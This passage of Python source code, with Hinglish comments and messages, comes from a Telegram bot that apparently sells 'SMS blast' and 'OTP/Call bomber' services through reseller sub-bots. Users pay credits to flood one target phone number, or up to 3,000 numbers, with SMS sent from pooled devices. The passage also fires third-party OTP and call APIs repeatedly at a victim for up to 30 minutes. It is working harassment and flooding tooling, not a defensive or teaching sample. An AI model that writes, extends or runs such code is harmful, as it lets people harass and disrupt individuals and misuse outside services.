                f"💰 <b>Credits:</b> <b>{amt:,}</b>\n\n"
                f"<i>Yeh code apne users ko share kar sakte ho!</i>",
                reply_markup=InlineKeyboardMarkup(inline_keyboard=[
                    [InlineKeyboardButton(text="🎁 Generate Another", callback_data="rs:gen_redeem"),
                     InlineKeyboardButton(text="🔙 Menu", callback_data="rs:home")]
                ]),
                parse_mode="HTML"
            )

        @child_R.callback_query(F.data == "rs:redeem_list")
        async def child_redeem_list(cq: CallbackQuery):
            if cq.from_user.id != owner_chat_id:
                await cq.answer("🚫 Owner Only!", show_alert=True)
                return
            d = load()
            r_codes = d.get("resellers", {}).get(uid_str, {}).get("redeem_codes", {})
            if not r_codes:
                await cq.message.edit_text(
                    "🎟 <b>No Redeem Codes Yet!</b>\n\nAbhi koi code generate nahi kiya.",
                    reply_markup=InlineKeyboardMarkup(inline_keyboard=[
                        [InlineKeyboardButton(text="🎁 Generate Code", callback_data="rs:gen_redeem")],
                        [InlineKeyboardButton(text="🔙 Back", callback_data="rs:home")]
                    ]),
                    parse_mode="HTML"
                )
                return
            unused = [(c, info) for c, info in r_codes.items() if not info.get("used")]
            used = [(c, info) for c, info in r_codes.items() if info.get("used")]
            lines = [
                f"🎟 <b>Redeem Codes ({len(r_codes)})</b>\n"
                f"🟢 Unused: <b>{len(unused)}</b> | 🔴 Used: <b>{len(used)}</b>\n"
                f"<code>{'━'*28}</code>"
            ]
            for c, info in unused[:15]:
                lines.append(f"🟢 <code>{c}</code> — <b>{info.get('amount', 0):,}</b> CR")
            for c, info in used[:5]:
                lines.append(f"🔴 <code>{c}</code> — <b>{info.get('amount', 0):,}</b> CR (by <code>{info.get('used_by')}</code>)")
            await cq.message.edit_text(
                "\n".join(lines),
                reply_markup=InlineKeyboardMarkup(inline_keyboard=[
                    [InlineKeyboardButton(text="🎁 Generate New", callback_data="rs:gen_redeem"),
                     InlineKeyboardButton(text="🔙 Back", callback_data="rs:home")]
                ]),
                parse_mode="HTML"
            )

        @child_R.callback_query(F.data.startswith("rs:users:"))
        async def child_users_list(cq: CallbackQuery):
            if cq.from_user.id != owner_chat_id:
                await cq.answer("🚫 Owner Only!", show_alert=True)
                return
            page = int(cq.data.split("rs:users:", 1)[1])
            d = load()
            r_users = d.get("resellers", {}).get(uid_str, {}).get("users", {})
            if not r_users:
                await cq.message.edit_text(
                    "👥 <b>No Users Yet!</b>\n\nAbhi tak koi user join nahi hua.",
                    reply_markup=InlineKeyboardMarkup(inline_keyboard=[
                        [InlineKeyboardButton(text="🔙 Back", callback_data="rs:home")]
                    ]),
                    parse_mode="HTML"
                )
                return
            items = list(r_users.items())
            per_page = 15
            total_pages = max(1, (len(items) + per_page - 1) // per_page)
            page = max(0, min(page, total_pages - 1))
            chunk = items[page * per_page : (page + 1) * per_page]
            lines = [f"👥 <b>Users ({len(items)}) — Page {page+1}/{total_pages}</b>\n<code>{'━'*28}</code>"]
            for u_id, u_info in chunk:
                lines.append(
                    f"• <code>{u_id}</code>: <b>{str(u_info.get('name','User'))[:14]}</b> — "
                    f"💰 <b>{u_info.get('credits',0):,}</b> CR (🔥 {u_info.get('uses',0)})"
                )
            nav = []
            if page > 0:
                nav.append(InlineKeyboardButton(text="⬅️ Prev", callback_data=f"rs:users:{page-1}"))
            nav.append(InlineKeyboardButton(text=f"{page+1}/{total_pages}", callback_data="noop"))
            if page < total_pages - 1:
                nav.append(InlineKeyboardButton(text="Next ➡️", callback_data=f"rs:users:{page+1}"))
            rows = [nav] if len(nav) > 1 else []
            rows.append([
                InlineKeyboardButton(text="💰 Add CR", callback_data="rs:add_credits"),
                InlineKeyboardButton(text="💸 Deduct CR", callback_data="rs:deduct_credits"),
            ])
            rows.append([InlineKeyboardButton(text="🔙 Back", callback_data="rs:home")])
            await cq.message.edit_text(
                "\n".join(lines),
                reply_markup=InlineKeyboardMarkup(inline_keyboard=rows),
                parse_mode="HTML"
            )

        @child_R.callback_query(F.data == "rs:stats")
        async def child_stats(cq: CallbackQuery):
            if cq.from_user.id != owner_chat_id:
                await cq.answer("🚫 Owner Only!", show_alert=True)
                return
            d = load()
            rdata = d.get("resellers", {}).get(uid_str, {})
            r_users = rdata.get("users", {})
            r_codes = rdata.get("redeem_codes", {})
            total_cr = sum(u.get("credits", 0) for u in r_users.values())
            total_uses = sum(u.get("uses", 0) for u in r_users.values())
            online_devs = len(get_cached_devices())
            await cq.message.edit_text(
                f"📊 <b>{brand} — LIVE STATS</b>\n"
                f"<code>{'━'*28}</code>\n"
                f"👥 <b>Total Users:</b> <b>{len(r_users):,}</b>\n"
                f"💰 <b>Circulating Credits:</b> <b>{total_cr:,}</b>\n"
                f"🔥 <b>User Blasts:</b> <b>{total_uses:,}</b>\n"
                f"🎁 <b>Codes Issued:</b> <b>{len(r_codes)}</b>\n"
                f"📡 <b>Online APIs:</b> <b>{online_devs:,}</b> Devices\n"
                f"📅 <b>Plan:</b> {_expiry_badge(rdata)}\n"
                f"<code>{'━'*28}</code>",
                reply_markup=InlineKeyboardMarkup(inline_keyboard=[
                    [InlineKeyboardButton(text="🔄 Refresh", callback_data="rs:stats"),
                     InlineKeyboardButton(text="🔙 Back", callback_data="rs:home")]
                ]),
                parse_mode="HTML"
            )

        @child_R.callback_query(F.data == "rs:broadcast")
        async def child_broadcast_btn(cq: CallbackQuery, state: FSMContext):
            if cq.from_user.id != owner_chat_id:
                await cq.answer("🚫 Owner Only!", show_alert=True)
                return
            await state.set_state(ChildFSM.broadcast_msg)
            await cq.message.edit_text(
                f"📢 <b>Broadcast to Users</b>\n"
                f"<code>{'━'*28}</code>\n\n"
                f"Jo message sabhi users ko bhejna hai type karo:",
                reply_markup=InlineKeyboardMarkup(inline_keyboard=[
                    [InlineKeyboardButton(text="❌ Cancel", callback_data="rs:home")]
                ]),
                parse_mode="HTML"
            )

        @child_R.message(ChildFSM.broadcast_msg)
        async def child_got_broadcast(msg: Message, state: FSMContext):
            if msg.from_user.id != owner_chat_id:
                await state.clear()
                return
            text_to_send = msg.text.strip()
            await state.clear()
            d = load()
            r_users = d.get("resellers", {}).get(uid_str, {}).get("users", {})
            succ = 0
            for u_id in r_users.keys():
                try:
                    await child_bot.send_message(int(u_id), f"📢 <b>Message from {brand}:</b>\n\n{text_to_send}", parse_mode="HTML")
                    succ += 1
                except Exception:
                    pass
            await msg.answer(
                f"📢 <b>Broadcast Complete!</b>\n"
                f"Sent to <b>{succ}/{len(r_users)}</b> users.",
                reply_markup=InlineKeyboardMarkup(inline_keyboard=[
                    [InlineKeyboardButton(text="🔙 Back", callback_data="rs:home")]
                ]),
                parse_mode="HTML"
            )

        # --- USER REDEEM & TRANSFER ---
        @child_R.callback_query(F.data == "rs:redeem")
        async def child_redeem_btn(cq: CallbackQuery, state: FSMContext):
            await state.set_state(ChildFSM.enter_redeem)
            await cq.message.edit_text(
                f"🎁 <b>Redeem Code</b>\n"
                f"<code>{'━'*28}</code>\n\n"
                f"Apna redeem code enter karo:",
                reply_markup=InlineKeyboardMarkup(inline_keyboard=[
                    [InlineKeyboardButton(text="❌ Cancel", callback_data="rs:home")]
                ]),
                parse_mode="HTML"
            )

        @child_R.message(ChildFSM.enter_redeem)
        async def child_got_redeem_code(msg: Message, state: FSMContext):
            code = msg.text.strip().upper()
            await state.clear()
            d = load()
            r_codes = d.get("resellers", {}).get(uid_str, {}).get("redeem_codes", {})
            if code not in r_codes:
                await msg.answer("❌ <b>Invalid Code!</b> Kripya sahi code check karein.", parse_mode="HTML")
                return
            c_info = r_codes[code]
            if c_info.get("used"):
                await msg.answer("❌ <b>Code Already Used!</b> Yeh code pehle hi redeem ho chuka hai.", parse_mode="HTML")
                return
            c_info["used"] = True
            c_info["used_by"] = msg.from_user.id
            c_info["used_at"] = int(time.time())
            amt = c_info.get("amount", 0)
            u_id = str(msg.from_user.id)
            r_users = d.setdefault("resellers", {}).setdefault(uid_str, {}).setdefault("users", {})
            u_entry = r_users.setdefault(u_id, {"name": msg.from_user.full_name, "credits": 0, "uses": 0, "joined_at": int(time.time())})
            u_entry["credits"] = u_entry.get("credits", 0) + amt
            save(d)
            await msg.answer(
                f"🎉 <b>Redeem Successful!</b>\n"
                f"<code>{'━'*28}</code>\n"
                f"💰 <b>+{amt:,}</b> credits aapke account me add ho gaye!\n"
                f"💳 <b>Total Credits:</b> <b>{u_entry['credits']:,}</b>",
                reply_markup=InlineKeyboardMarkup(inline_keyboard=[
                    [InlineKeyboardButton(text="💣 Single Blast", callback_data="rs:blast"),
                     InlineKeyboardButton(text="💥 Bulk Blast", callback_data="rs:bulk_blast")],
                    [InlineKeyboardButton(text="🔙 Home", callback_data="rs:home")]
                ]),
                parse_mode="HTML"
            )

        @child_R.callback_query(F.data == "rs:transfer")
        async def child_transfer_btn(cq: CallbackQuery, state: FSMContext):
            if _is_expired():
                await cq.answer("⛔ Plan Expired!", show_alert=True)
                return
            d = load()
            cr = d.get("resellers", {}).get(uid_str, {}).get("users", {}).get(str(cq.from_user.id), {}).get("credits", 0)
            if cr <= 0:
                await cq.answer("❌ Transfer karne ke liye credits nahi hain!", show_alert=True)
                return
            await state.set_state(ChildFSM.transfer_uid)
            await cq.message.edit_text(
                f"💸 <b>Transfer Credits</b>\n"
                f"<code>{'━'*28}</code>\n"
                f"💰 <b>Your Balance:</b> <b>{cr:,}</b> CR\n\n"
                f"Receiver ka <b>Telegram Chat ID</b> bhejo:",
                reply_markup=InlineKeyboardMarkup(inline_keyboard=[
                    [InlineKeyboardButton(text="❌ Cancel", callback_data="rs:home")]
                ]),
                parse_mode="HTML"
            )

        @child_R.message(ChildFSM.transfer_uid)
        async def child_got_transfer_uid(msg: Message, state: FSMContext):
            try:
                recv_uid = int(msg.text.strip())
            except ValueError:
                await msg.answer("❌ Valid numeric Chat ID bhejo!", parse_mode="HTML")
                return
            if recv_uid == msg.from_user.id:
                await msg.answer("❌ Apne aap ko transfer nahi kar sakte!", parse_mode="HTML")
                return
            await state.update_data(recv_uid=recv_uid)
            await state.set_state(ChildFSM.transfer_amt)
            await msg.answer(
                f"👤 <b>Receiver ID:</b> <code>{recv_uid}</code>\n\n"
                f"Kitne credits transfer karne hain?",
                reply_markup=InlineKeyboardMarkup(inline_keyboard=[
                    [InlineKeyboardButton(text="❌ Cancel", callback_data="rs:home")]
                ]),
                parse_mode="HTML"
            )

        @child_R.message(ChildFSM.transfer_amt)
        async def child_got_transfer_amt(msg: Message, state: FSMContext):
            try:
                amt = int(msg.text.strip())
                if amt <= 0:
                    raise ValueError
            except ValueError:
                await msg.answer("❌ Valid positive number bhejo!", parse_mode="HTML")
                return
            data = await state.get_data()
            recv_uid = data.get("recv_uid")
            await state.clear()
            d = load()
            r_users = d.setdefault("resellers", {}).setdefault(uid_str, {}).setdefault("users", {})
            sender_entry = r_users.setdefault(str(msg.from_user.id), {"name": msg.from_user.full_name, "credits": 0, "uses": 0, "joined_at": int(time.time())})
            if sender_entry.get("credits", 0) < amt:
                await msg.answer(f"❌ Low Balance! Aapke paas sirf <b>{sender_entry.get('credits', 0):,}</b> credits hain.", parse_mode="HTML")
                return
            sender_entry["credits"] -= amt
            recv_entry = r_users.setdefault(str(recv_uid), {"name": str(recv_uid), "credits": 0, "uses": 0, "joined_at": int(time.time())})
            recv_entry["credits"] = recv_entry.get("credits", 0) + amt
            save(d)
            await msg.answer(
                f"✅ <b>Transfer Successful!</b>\n"
                f"<code>{'━'*28}</code>\n"
                f"👤 <b>To:</b> <code>{recv_uid}</code>\n"
                f"💸 <b>Sent:</b> <b>{amt:,}</b> CR\n"
                f"💳 <b>Remaining:</b> <b>{sender_entry['credits']:,}</b> CR",
                reply_markup=InlineKeyboardMarkup(inline_keyboard=[
                    [InlineKeyboardButton(text="🔙 Home", callback_data="rs:home")]
                ]),
                parse_mode="HTML"
            )
            try:
                await child_bot.send_message(
                    recv_uid,
                    f"🎉 <b>Credits Received!</b>\n<code>{msg.from_user.id}</code> ne aapko <b>+{amt:,}</b> credits bheje hain!",
                    parse_mode="HTML"
                )
            except Exception:
                pass

        # --- STOP BUTTON FOR CHILD BOT ---
        @child_R.callback_query(F.data == "user:stop_send")
        async def child_stop_send(cq: CallbackQuery):
            s_key = _session_key(child_bot, cq.from_user.id)
            async with SESSIONS_LOCK:
                session = USER_SESSIONS.get(s_key)
                if not session or (session.task and session.task.done()):
                    await cq.answer("✅ Sending already complete ya koi active sending nahi!", show_alert=True)
                    return
                session.cancelled = True
            await cq.answer("🛑 Stop signal bhej diya! Blast ruk raha hai...", show_alert=True)

        # --- USER BLAST ACTIONS ---
        @child_R.callback_query(F.data == "rs:blast")
        async def child_blast_start(cq: CallbackQuery, state: FSMContext):
            if _is_expired():
                await cq.answer("⛔ Plan Expired!", show_alert=True)
                return
            d = load()
            cr = d.get("resellers", {}).get(uid_str, {}).get("users", {}).get(str(cq.from_user.id), {}).get("credits", 0)
            if cr < 1 and cq.from_user.id != owner_chat_id:
                await cq.answer("❌ Credits nahi hain! Code redeem karein ya owner se contact karein.", show_alert=True)
                return
            await state.set_state(ChildFSM.blast_target)
            await cq.message.edit_text(
                f"💣 <b>{brand} — Single Blast</b>\n"
                f"<code>{'━'*28}</code>\n\n"
                f"<b>STEP 1/3 — TARGET NUMBER</b>\n\n"
                f"Target mobile number enter karo:\n"
                f"<code>+919876543210</code>",
                reply_markup=InlineKeyboardMarkup(inline_keyboard=[
                    [InlineKeyboardButton(text="❌ Cancel", callback_data="rs:home")]
                ]),
                parse_mode="HTML"
            )

        @child_R.message(ChildFSM.blast_target)
        async def child_got_blast_target(msg: Message, state: FSMContext):
            if not msg.text:
                await msg.answer("❌ Valid mobile number enter karein!", parse_mode="HTML")
                return
            num = msg.text.strip().replace(" ", "")
            if not (num.replace("+", "").isdigit() and len(num) >= 7):
                await msg.answer("❌ Valid mobile number enter karein!", parse_mode="HTML")
                return
            await state.update_data(blast_num=num)
            await state.set_state(ChildFSM.blast_msg)
            await msg.answer(
                f"🎯 <b>Target:</b> <code>{mask_number(num)}</code>\n\n"
                f"<b>STEP 2/3 — MESSAGE</b>\n\n"
                f"SMS me jo message bhejni hai enter karo:",
                reply_markup=InlineKeyboardMarkup(inline_keyboard=[
                    [InlineKeyboardButton(text="❌ Cancel", callback_data="rs:home")]
                ]),
                parse_mode="HTML"
            )

        @child_R.message(ChildFSM.blast_msg)
        async def child_got_blast_msg(msg: Message, state: FSMContext):
            if not msg.text:
                await msg.answer("❌ Text message enter karo!", parse_mode="HTML")
                return
            await state.update_data(blast_msg=msg.text.strip())
            dur_kb = InlineKeyboardMarkup(inline_keyboard=[
                [InlineKeyboardButton(text="⚡ 30 Sec", callback_data="rs:dur:30"),
                 InlineKeyboardButton(text="🔥 60 Sec", callback_data="rs:dur:60")],
                [InlineKeyboardButton(text="🚀 120 Sec", callback_data="rs:dur:120"),
                 InlineKeyboardButton(text="💥 300 Sec", callback_data="rs:dur:300")],
                [InlineKeyboardButton(text="❌ Cancel", callback_data="rs:home")]
            ])
            await msg.answer(
                f"✅ <b>Message Saved!</b>\n\n"
                f"<b>STEP 3/3 — DURATION</b>\n\n"
                f"Blast ka duration select karo:",
                reply_markup=dur_kb,
                parse_mode="HTML"
            )

        @child_R.callback_query(F.data.startswith("rs:dur:"))
        async def child_blast_exec(cq: CallbackQuery, state: FSMContext):
            dur = int(cq.data.split("rs:dur:", 1)[1])
            data = await state.get_data()
            await state.clear()
            num = data.get("blast_num")
            txt = data.get("blast_msg", "Hello")
            if not num:
                await cq.answer("❌ Error: Target missing!", show_alert=True)
                return

            d = load()
            devs = await ensure_online_devices(d)
            if not devs:
                await cq.message.edit_text("❌ No active Firebase devices online right now! Try again in a minute.", reply_markup=InlineKeyboardMarkup(inline_keyboard=[[InlineKeyboardButton(text="🔙 Home", callback_data="rs:home")]]))
                return

            u_id = str(cq.from_user.id)
            r_users = d.setdefault("resellers", {}).setdefault(uid_str, {}).setdefault("users", {})
            u_entry = r_users.setdefault(u_id, {"name": cq.from_user.full_name, "credits": 0, "uses": 0, "joined_at": int(time.time())})
            if cq.from_user.id != owner_chat_id:
                curr_cr = u_entry.get("credits", 0)
                if curr_cr < 1:
                    await cq.answer("❌ Low Credits!", show_alert=True)
                    return
                u_entry["credits"] = max(0, curr_cr - 1)
            u_entry["uses"] = u_entry.get("uses", 0) + 1
            save(d)

            await cq.message.edit_text(
                f"🚀 <b>{brand} — BLAST LAUNCHED!</b>\n"
                f"<code>{'━'*28}</code>\n"
                f"🎯 <b>Target:</b> <code>{mask_number(num)}</code>\n"
                f"⏱ <b>Duration:</b> <b>{fmt_duration(dur)}</b>\n"
                f"📡 <b>Devices:</b> <b>{len(devs)}</b>\n"
                f"<code>{'━'*28}</code>\n"
                f"<i>🔥🔥 FIRING ULTRA PARALLEL ENGINE 🔥🔥</i>",
                parse_mode="HTML"
            )
            asyncio.create_task(run_sms_blast_timed(child_bot, cq.message, cq.from_user.id, num, txt, dur, devs, is_reseller=True))

        # --- USER BULK BLAST ACTIONS (UP TO 3,000 NUMBERS, HYPER SPEED) ---
        @child_R.callback_query(F.data == "rs:bulk_blast")
        async def child_bulk_start(cq: CallbackQuery, state: FSMContext):
            if _is_expired():
                await cq.answer("⛔ Plan Expired!", show_alert=True)
                return
            d = load()
            cr = d.get("resellers", {}).get(uid_str, {}).get("users", {}).get(str(cq.from_user.id), {}).get("credits", 0)
            if cr < 1 and cq.from_user.id != owner_chat_id:
                await cq.answer("❌ Credits nahi hain! Code redeem karein ya owner se contact karein.", show_alert=True)
                return
            await state.update_data(bulk_nums=[])
            await state.set_state(ChildFSM.bulk_targets)
            await cq.message.edit_text(
                f"💥 <b>{brand} — HYPER BULK BLAST</b>\n"
                f"<code>{'━'*28}</code>\n\n"
                f"<b>STEP 1/3 — TARGET NUMBERS (UP TO {MAX_BULK_NUMBERS:,})</b>\n\n"
                f"• <b>Text paste:</b> comma / newline / space separated\n"
                f"<code>+919876543210, +918765432109</code>\n\n"
                f"• <b>File upload (Recommended for 1500–3000):</b>\n"
                f"Apni <code>.txt</code> ya <code>.csv</code> file direct bhejo!\n\n"
                f"<i>⚡ Capacity: {MAX_BULK_NUMBERS:,} numbers | 500+ numbers in 10–20s</i>",
                reply_markup=InlineKeyboardMarkup(inline_keyboard=[
                    [InlineKeyboardButton(text="❌ Cancel", callback_data="rs:home")]
                ]),
                parse_mode="HTML"
            )

        @child_R.callback_query(F.data == "rs:bulk_add_more")
        async def child_bulk_add_more(cq: CallbackQuery, state: FSMContext):
            await cq.answer()
            data = await state.get_data()
            cur_cnt = len(data.get("bulk_nums", []))
            await state.set_state(ChildFSM.bulk_targets)
            await cq.message.edit_text(
                f"➕ <b>Add More Numbers</b> (Currently: <b>{cur_cnt:,}</b> / <b>{MAX_BULK_NUMBERS:,}</b>)\n\n"
                f"Agla batch paste karo ya <code>.txt/.csv</code> file bhejo:",
                reply_markup=InlineKeyboardMarkup(inline_keyboard=[
                    [InlineKeyboardButton(text="❌ Cancel", callback_data="rs:home")]
                ]),
                parse_mode="HTML"
            )

        @child_R.message(ChildFSM.bulk_targets)
        async def child_got_bulk_targets(msg: Message, state: FSMContext):
            new_nums, total_found = await extract_numbers_from_message(msg, limit=MAX_BULK_NUMBERS)
            if total_found == -1:
                await msg.answer("❌ Sirf <code>.txt</code> ya <code>.csv</code> file bhejo ya numbers paste karo!", parse_mode="HTML")
                return
            if not new_nums:
                await msg.answer("❌ Valid numbers nahi mile! Comma/newline separated numbers ya <code>.txt</code> file bhejo.", parse_mode="HTML")
                return

            data = await state.get_data()
            existing = data.get("bulk_nums", [])
            seen = set(existing)
            merged = list(existing)
            for n in new_nums:
                if n not in seen:
                    seen.add(n)
                    merged.append(n)
                    if len(merged) >= MAX_BULK_NUMBERS:
                        break

            if total_found > MAX_BULK_NUMBERS or len(existing) + len(new_nums) > MAX_BULK_NUMBERS:
                await msg.answer(f"⚠️ Max <b>{MAX_BULK_NUMBERS:,}</b> numbers allowed! First <b>{len(merged):,}</b> locked.", parse_mode="HTML")

            await state.update_data(bulk_nums=merged)
            await state.set_state(ChildFSM.bulk_msg)
            kb_rows = []
            if len(merged) < MAX_BULK_NUMBERS:
                kb_rows.append([InlineKeyboardButton(text=f"➕ Add More ({len(merged):,}/{MAX_BULK_NUMBERS:,})", callback_data="rs:bulk_add_more")])
            kb_rows.append([InlineKeyboardButton(text="❌ Cancel", callback_data="rs:home")])
            await msg.answer(
                f"✅ <b>{len(merged):,} Targets Locked!</b>\n"
                f"<code>{'━'*28}</code>\n"
                + "\n".join([f"🎯 <code>{mask_number(x)}</code>" for x in merged[:5]])
                + (f"\n<i>...and {len(merged)-5:,} more targets</i>" if len(merged) > 5 else "")
                + f"\n\n<b>STEP 2/3 — MESSAGE</b>\n\nJo message bhejni hai enter karo:",
                reply_markup=InlineKeyboardMarkup(inline_keyboard=kb_rows),
                parse_mode="HTML"
            )

        @child_R.message(ChildFSM.bulk_msg)
        async def child_got_bulk_msg(msg: Message, state: FSMContext):
            if not msg.text:
                await msg.answer("❌ Text message enter karo!", parse_mode="HTML")
                return
            await state.update_data(bulk_msg=msg.text.strip())
            dur_kb = InlineKeyboardMarkup(inline_keyboard=[
                [InlineKeyboardButton(text="⚡ 1 Round (All)", callback_data="rs:bdur:0"),
                 InlineKeyboardButton(text="⚡ 15 Sec", callback_data="rs:bdur:15")],
                [InlineKeyboardButton(text="⚡ 30 Sec", callback_data="rs:bdur:30"),
                 InlineKeyboardButton(text="🔥 60 Sec", callback_data="rs:bdur:60")],
                [InlineKeyboardButton(text="🚀 120 Sec", callback_data="rs:bdur:120"),
                 InlineKeyboardButton(text="💥 300 Sec", callback_data="rs:bdur:300")],
                [InlineKeyboardButton(text="❌ Cancel", callback_data="rs:home")]
            ])
            await msg.answer(
                f"✅ <b>Message Saved!</b>\n\n"
                f"<b>STEP 3/3 — DURATION / MODE</b>\n\n"
                f"<i>'1 Round' se sabhi numbers par instant blast hota hai (10–20s for 500+):</i>",
                reply_markup=dur_kb,
                parse_mode="HTML"
            )

        @child_R.callback_query(F.data.startswith("rs:bdur:"))
        async def child_bulk_exec(cq: CallbackQuery, state: FSMContext):
            dur = int(cq.data.split("rs:bdur:", 1)[1])
            data = await state.get_data()
            await state.clear()
            numbers = data.get("bulk_nums", [])
            txt = data.get("bulk_msg", "Hello")
            if not numbers:
                await cq.answer("❌ Error: Numbers missing!", show_alert=True)
                return

            d = load()
            devs = await ensure_online_devices(d)
            if not devs:
                await cq.message.edit_text("❌ No active Firebase devices online right now! Try again in a minute.", reply_markup=InlineKeyboardMarkup(inline_keyboard=[[InlineKeyboardButton(text="🔙 Home", callback_data="rs:home")]]))
                return

            u_id = str(cq.from_user.id)
            r_users = d.setdefault("resellers", {}).setdefault(uid_str, {}).setdefault("users", {})
            u_entry = r_users.setdefault(u_id, {"name": cq.from_user.full_name, "credits": 0, "uses": 0, "joined_at": int(time.time())})
            if cq.from_user.id != owner_chat_id:
                curr_cr = u_entry.get("credits", 0)
                if curr_cr < 1:
                    await cq.answer("❌ Low Credits!", show_alert=True)
                    return
                u_entry["credits"] = max(0, curr_cr - 1)
            u_entry["uses"] = u_entry.get("uses", 0) + 1
            save(d)

            dur_disp = "⚡ 1 Round (All)" if dur == 0 else fmt_duration(dur)
            await cq.message.edit_text(
                f"💣 <b>{brand} — HYPER BULK LAUNCHED!</b>\n"
                f"<code>{'━'*28}</code>\n"
                f"🎯 <b>Targets:</b> <b>{len(numbers):,}</b> numbers\n"
                f"⏱ <b>Mode:</b> <b>{dur_disp}</b>\n"
                f"📡 <b>Devices:</b> <b>{len(devs):,}</b>\n"
                f"<code>{'━'*28}</code>\n"
                f"<i>⚡ Unified 1500x parallel bulk engine started!</i>",
                parse_mode="HTML"
            )
            asyncio.create_task(
                run_bulk_sms_blast_timed(
                    child_bot, cq.message, cq.from_user.id,
                    numbers, txt, dur, devs,
                    is_reseller=True, brand=brand
                )
            )

        child_dp.include_router(child_R)
        # Update started status
        d = load()
        if uid_str in d.get("resellers", {}):
            d["resellers"][uid_str]["started"] = True
            save(d)

        log.info(f"[RESELLER BOT] Starting bot for {brand} (owner: {owner_chat_id})")
        task = asyncio.create_task(child_dp.start_polling(child_bot))
        RESELLER_BOTS[uid_str] = task
        await task
    except Exception as e:
        log.error(f"[RESELLER BOT] Error for {brand}: {e}")
        d = load()
        if uid_str in d.get("resellers", {}):
            d["resellers"][uid_str]["started"] = False
            save(d)


# Restart reseller bots on startup
async def restart_reseller_bots():
    d = load()
    resellers = d.get("resellers", {})
    for uid_str, rdata in resellers.items():
        if rdata.get("token"):
            # Skip expired resellers
            import time as _rt
            exp_at = rdata.get("expires_at", 0)
            if exp_at > 0 and _rt.time() > exp_at:
                log.warning(f"[RESELLER] Skipping expired bot for {rdata.get('brand_name', '?')} (expired)")
                continue
            log.info(f"[RESELLER] Auto-restarting bot for {rdata.get('brand_name', '?')}")
            task = asyncio.create_task(start_reseller_bot(
                rdata["token"], rdata.get("brand_name", "Bot"),
                rdata.get("owner_chat_id", 0), rdata.get("owner_username", ""),
                uid_str
            ))
            RESELLER_BOTS[uid_str] = task


# ================= OTP / CALL BOMBER (external APIs) =================
def _bomber_norm(txt: str) -> str:
    d = re.sub(r"\D", "", txt or "")
    if len(d) > 10 and d.startswith("91"):
        d = d[-10:]
    return d

def _bomb_api_count(kind: str) -> int:
    if kind == "call":
        return len([c for c in API_CONFIGS if c.get("type") == "call"])
    return len([c for c in API_CONFIGS if c.get("type") in ("sms", "whatsapp")])


def bomb_duration_kb(kind: str) -> InlineKeyboardMarkup:
    """OTP/Call bomber ke liye heavy-duty duration pad."""
    opts = [
        ("⚡ 30 s", 30), ("🔥 1 ᴍɪɴ", 60),
        ("🚀 3 ᴍɪɴ", 180), ("💥 5 ᴍɪɴ", 300),
        ("⚡ 10 ᴍɪɴ", 600), ("⏱ 30 ᴍɪɴ", 1800),
    ]
    rows = []
    for i in range(0, len(opts), 2):
        rows.append([
            InlineKeyboardButton(text=lbl, callback_data=f"bomb:dur:{secs}", style="success" if secs == 60 else "primary")
            for lbl, secs in opts[i:i + 2]
        ])
    rows.append([
        InlineKeyboardButton(text="✍️ Cᴜsᴛᴏᴍ Tɪᴍᴇ", callback_data="bomb:dur:custom", style="primary"),
        InlineKeyboardButton(text="❌ Cᴀɴᴄᴇʟ", callback_data=f"bomb:open:{kind}", style="danger")
    ])
    return InlineKeyboardMarkup(inline_keyboard=rows)


async def _launch_bomber(bot: Bot, chat_id: int, num: str, secs: int, kind: str):
    icon = "📞" if kind == "call" else "💥"
    name = "CALL BOMBER" if kind == "call" else "OTP BOMBER"
    apis = _bomb_api_count(kind)
    secs = max(10, int(secs))
    prog = await bot.send_message(
        chat_id,
        f"{icon} <b>𝗦𝗛𝗨𝗥𝗨 𝗫 𝗕𝗢𝗠𝗕𝗘𝗥</b> ▸ {name}  {ui_spark()}\n"
        "<code>╭──────────────────────────╮</code>\n"
        f"<code>│</code> 🎯 <b>Target</b> ▸ <code>{num}</code>\n"
        f"<code>│</code> 🔥 <b>Mode</b>   ▸ <b>5× HIT / API</b>\n"
        f"<code>│</code> 📡 <b>APIs</b>   ▸ <b>{apis:,}</b> live\n"
        f"<code>│</code> ⏱ <b>Timer</b>  ▸ <b>{secs}s</b>\n"
        "<code>╰──────────────────────────╯</code>\n"
        f"{ui_frame()} <i>Firing on all APIs...</i>",
        parse_mode="HTML")
    asyncio.create_task(run_bomber(bot, chat_id, prog.message_id, num, secs, kind))
    log.info(f"[BOMBER] {kind} start target={num} dur={secs}s")


@R.callback_query(F.data == "bomb:otp")
@R.callback_query(F.data == "bomb:call")
@R.callback_query(F.data.startswith("bomb:open:"))
async def bomb_open(cq: CallbackQuery, state: FSMContext):
    ans = asyncio.create_task(_safe_answer(cq))  # ⚡ turant
    kind = "call" if cq.data == "bomb:call" else "otp"
    if cq.data.startswith("bomb:open:"):
        kind = cq.data.split("bomb:open:", 1)[1]
    await state.set_state(S.call_number if kind == "call" else S.otp_number)
    await state.update_data(bomb_kind=kind)
    icon = "📞" if kind == "call" else "💥"
    name = "CALL BOMBER" if kind == "call" else "OTP BOMBER"
    apis = _bomb_api_count(kind)
    await asyncio.gather(ans, _try(_edit_card(
        cq,
        f"{icon} <b>𝗦𝗛𝗨𝗥𝗨 𝗫 𝗕𝗢𝗠𝗕𝗘𝗥</b> ▸ {name}  {ui_spark()}\n"
        "<code>╭──────────────────────────╮</code>\n"
        f"<code>│</code> 📡 <b>APIs</b> ▸ <b>{apis:,}</b> live fire lanes\n"
        f"<code>│</code> 🔥 <b>Power</b> ▸ <b>5× HIT / API</b>\n"
        "<code>╰──────────────────────────╯</code>\n\n"
        f"📱 Target ka <b>10 digit mobile number</b> bhejo:\n"
        f"<i>Example: 8850039103</i>",
        InlineKeyboardMarkup(inline_keyboard=[]))))

@R.message(F.text.contains("ᴏᴛᴘ") & F.text.contains("ʙᴏᴍʙᴇʀ"))
async def bomb_otp_btn(msg: Message, state: FSMContext):
    await state.set_state(S.otp_number)
    await state.update_data(bomb_kind="otp")
    apis = _bomb_api_count("otp")
    await msg.answer(
        f"💥 <b>𝗢𝗧𝗣 𝗕𝗢𝗠𝗕𝗘𝗥</b>  {ui_spark()}\n"
        "<code>────────────────────────────</code>\n"
        f"📡 <b>{apis:,}</b> live APIs  •  🔥 <b>5× HIT / API</b>\n\n"
        f"📱 Target ka <b>10 digit number</b> bhejo:\n"
        f"<i>Example: 8850039103</i>",
        parse_mode="HTML")

@R.message(F.text.contains("ᴄᴀʟʟ") & F.text.contains("ʙᴏᴍʙᴇʀ"))
async def bomb_call_btn(msg: Message, state: FSMContext):
    await state.set_state(S.call_number)
    await state.update_data(bomb_kind="call")
    apis = _bomb_api_count("call")
    await msg.answer(
